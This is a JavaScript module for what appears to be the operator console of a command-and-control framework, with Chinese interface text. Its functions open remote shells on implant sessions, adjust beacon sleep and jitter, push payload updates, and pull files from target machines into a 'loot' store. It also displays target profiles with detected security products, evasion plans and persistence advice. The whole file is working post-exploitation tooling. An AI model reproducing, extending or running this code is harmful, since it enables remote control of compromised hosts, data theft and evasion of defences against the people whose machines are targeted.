// F1/F4/F5/F7/F9 运维面板：热更新、PTY 终端、分块传输、画像、热配置。
const OPS = { pty: null, updateTimer: null, xferTimer: null };
const b64utf8 = s => btoa(unescape(encodeURIComponent(s)));
const unb64 = s => { try { return new TextDecoder("utf-8").decode(Uint8Array.from(atob(s), c => c.charCodeAt(0))); } catch (e) { return ""; } };
function opsLog(id, s) { const e = $(id); if (e) { e.textContent += s; e.scrollTop = e.scrollHeight; } }
function opsStatus(id, s) { const e = $(id); if (e) e.textContent = s || ""; }
function opsKV(id, s) { const e = $(id); if (e) e.innerHTML = s || ""; }

async function ptyOpen() {
  if (!S.cur) return toast("先选择会话", true);
  try {
    const j = await api("/api/term/open", {method:"POST", body:{session:S.cur, shell:$("pty-shell").value, cols:100, rows:30}});
    OPS.pty = j.stream || j.stream_id || j.id;
    opsKV("pty-badge", "已连接 <b>" + esc(OPS.pty) + "</b>");
    opsLog("pty-out", "\n[PTY] opened " + OPS.pty + "\n");
  } catch (e) { toast("PTY 打开失败: " + e.message, true); }
}
async function ptyClose() {
  if (!OPS.pty) return;
  try { await api("/api/term/close", {method:"POST", body:{stream:OPS.pty}}); } catch (e) {}
  OPS.pty = null; opsKV("pty-badge", "未连接");
}
async function ptySend() {
  if (!OPS.pty) return toast("先打开 PTY", true);
  const i = $("pty-input"), s = i.value + "\r"; i.value = "";
  try { await api("/api/term/input", {method:"POST", body:{stream:OPS.pty, data_b64:b64utf8(s)}}); }
  catch (e) { toast("PTY 输入失败: " + e.message, true); }
}

async function opsLoadCfg() {
  if (!S.cur) return toast("先选择会话", true);
  try {
    const j = await api("/api/sessions/" + S.cur + "/config");
    $("ops-sleep").value = j.sleep; $("ops-jitter").value = j.jitter;
    opsStatus("ops-cfg-st", "已读取会话 " + S.cur + "\n" + JSON.stringify(j.runtime_config || j, null, 2));
  } catch (e) { toast("读取配置失败: " + e.message, true); }
}
async function opsApplyCfg() {
  if (!S.cur) return;
  const patch = {sleep:Number($("ops-sleep").value), jitter:Number($("ops-jitter").value)};
  try {
    const j = await api("/api/sessions/" + S.cur + "/config", {method:"PATCH", body:{patch}});
    opsStatus("ops-cfg-st", "已下发 seq=" + (j.seq || "?") + "，等待载荷 config_ack…\n" + JSON.stringify(j, null, 2));
  } catch (e) { toast("应用配置失败: " + e.message, true); }
}
async function opsProfile() {
  if (!S.cur) return toast("先选择会话", true);
  const box = $("ops-profile-out");
  try {
    const j = await api("/api/sessions/" + S.cur + "/profile");
    const env = j.env || {}, advice = j.advice || {}, tags = j.tags || [];
    const risk = advice.risk || "unknown";
    const sec = (env.security_products || []).map(p => p.name || p).join("、") || "无";
    const plan = (advice.ops_plan || []).join(" → ") || "无（最轻上线）";
    const persist = (advice.persistence || []).join(" / ") || "不落地";
    opsKV("ops-profile-kv", "<span>risk <b>" + esc(risk.toUpperCase()) + "</b></span><span>tags <b>" + tags.length + "</b></span>");
    box.innerHTML =
      '<div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">' +
      '<span class="ops-risk ' + esc(risk) + '">' + esc(String(risk).toUpperCase()) + '</span>' +
      '<span>' + tags.map(t => '<code style="margin-right:4px">' + esc(t) + '</code>').join(" ") + '</span></div>' +
      '<div class="ops-profile-grid">' +
      '<dt>系统</dt><dd>' + esc((env.os || "?") + " " + (env.os_version || "") + " / " + (env.arch || "")) + '</dd>' +
      '<dt>权限 / 域</dt><dd>' + (env.is_admin ? "管理员" : "普通用户") + " · " + (env.domain || "-") + '</dd>' +
      '<dt>安全产品</dt><dd>' + esc(sec) + '</dd>' +
      '<dt>风险</dt><dd>' + esc(String(risk)) + '</dd>' +
      '<dt>对抗计划</dt><dd><code>' + esc(plan) + '</code></dd>' +
      '<dt>持久化建议</dt><dd><code>' + esc(persist) + '</code></dd>' +
      '<dt>说明</dt><dd>' + esc(advice.notes || "-") + '</dd>' +
      '</div><details style="margin-top:8px"><summary class="hint">原始 JSON</summary>' +
      '<pre style="white-space:pre-wrap;margin:6px 0 0">' + esc(JSON.stringify(j, null, 2)) + '</pre></details>';
  } catch (e) { toast("读取画像失败: " + e.message, true); }
}
async function opsUpdate() {
  if (!S.cur) return toast("先选择会话", true);
  const name = $("ops-payload").value.trim();
  if (!name) return toast("填写 payload_name", true);
  const body = {session:S.cur, payload_name:name, inband:$("ops-inband").checked};
  if ($("ops-url").value.trim()) body.url_base = $("ops-url").value.trim();
  try {
    const j = await api("/api/update", {method:"POST", body});
    const uid = j.update_id;
    opsKV("ops-upd-kv", "update_id <b>" + esc(uid) + "</b>");
    opsStatus("ops-upd-st", "已下发，等待载荷回报…");
    clearInterval(OPS.updateTimer);
    OPS.updateTimer = setInterval(async () => {
      try {
        const u = await api("/api/update/" + uid);
        opsStatus("ops-upd-st", "status: " + u.status + "\nstage:  " + u.stage + (u.error ? "\nerror:  " + u.error : ""));
        if (u.status === "done" || u.status === "failed") clearInterval(OPS.updateTimer);
      } catch (e) { clearInterval(OPS.updateTimer); }
    }, 1000);
  } catch (e) { toast("热更新失败: " + e.message, true); }
}

async function xferLoadLoot() {
  const dl = $("xfer-loot-list"); if (!dl) return;
  try {
    const j = await api("/api/loot");
    dl.innerHTML = "";
    (j.loot || []).filter(it => !it.dir).slice(0, 200).forEach(it => {
      const o = document.createElement("option"); o.value = it.name; dl.appendChild(o);
    });
  } catch (e) {}
}
function opsXferPoll(id, prefix, isPut) {
  clearInterval(OPS.xferTimer);
  const btn = $(isPut ? "xfer-put-btn" : "xfer-get-btn");
  if (btn) btn.disabled = true;
  const render = async () => {
    try {
      const x = await api("/api/xfer/" + id);
      const pct = x.size > 0 ? Math.min(100, Math.round(100 * x.offset / x.size)) : (x.state === "done" ? 100 : 0);
      $(prefix + "-bar").style.width = pct + "%";
      opsKV(prefix + "-kv", "xfer <b>" + esc(x.xfer_id) + "</b> · " + esc(x.state) + " · " + pct + "%");
      let s = "state:  " + x.state + "\nprogress: " + x.offset + " / " + x.size + " bytes (" + pct + "%)\n" +
              "wire:   " + (x.wire_bytes || 0) + "  raw: " + (x.raw_bytes || 0) + "\nencoding: " + x.enc + " · chunk " + x.chunk_size;
      if (x.saved_path) s += "\nsaved:  " + x.saved_path;
      if (x.error) s += "\nerror:  " + x.error;
      opsStatus(prefix + "-st", s);
      if (["done", "failed", "cancelled"].includes(x.state)) {
        clearInterval(OPS.xferTimer); if (btn) btn.disabled = false;
        if (x.state === "done" && !isPut) xferLoadLoot();
      }
    } catch (e) { clearInterval(OPS.xferTimer); if (btn) btn.disabled = false; }
  };
  render();
  OPS.xferTimer = setInterval(render, 500);
}
async function xferGet() {
  if (!S.cur) return toast("先选择会话", true);
  const path = $("xfer-get-path").value.trim(); if (!path) return toast("填写目标机路径", true);
  try {
    const body = {session:S.cur, path, enc:$("xfer-get-enc").value};
    if ($("xfer-get-name").value.trim()) body.name = $("xfer-get-name").value.trim();
    const j = await api("/api/xfer/get", {method:"POST", body});
    opsXferPoll(j.xfer_id, "xfer-get", false);
  } catch (e) { toast("下载失败: " + e.message, true); }
}
async function xferPut() {
  if (!S.cur) return toast("先选择会话", true);
  const local = $("xfer-put-local").value.trim(), remote = $("xfer-put-remote").value.trim();
  if (!local || !remote) return toast("填写 loot 文件名和目标路径", true);
  try {
    const j = await api("/api/xfer/put", {method:"POST", body:{session:S.cur,
      local_path:local, remote_path:remote, enc:$("xfer-put-enc").value,
      rate_kbps:Number($("xfer-put-rate").value || 0)}});
    opsXferPoll(j.xfer_id, "xfer-put", true);
  } catch (e) { toast("上传失败: " + e.message, true); }
}

function opsTabChange(name) {
  if (name === "xfer") xferLoadLoot();
  else if (name === "ops" && S.cur) opsLoadCfg();
  if (name !== "pty" && OPS.pty) ptyClose();
}
function opsOnEvent(k, d) {
  if (!OPS.pty || d.stream !== OPS.pty) return;
  if (k === "term_data" && d.data) opsLog("pty-out", unb64(d.data));
  else if (k === "term_exit") { opsLog("pty-out", "\n[exit " + d.code + "]\n"); OPS.pty = null; opsKV("pty-badge", "已退出"); }
  else if (k === "term_error") opsLog("pty-out", "\n[error] " + (d.error || "") + "\n");
}
document.addEventListener("DOMContentLoaded", () => {
  if (!$("p-ops")) return;
  $("pty-open").onclick = ptyOpen; $("pty-close").onclick = ptyClose;
  $("pty-send").onclick = ptySend;
  $("pty-input").onkeydown = e => { if (e.key === "Enter") { e.preventDefault(); ptySend(); } };
  $("ops-cfg-load").onclick = opsLoadCfg; $("ops-cfg-apply").onclick = opsApplyCfg;
  $("ops-profile-btn").onclick = opsProfile; $("ops-upd-btn").onclick = opsUpdate;
  $("xfer-get-btn").onclick = xferGet; $("xfer-put-btn").onclick = xferPut;
});
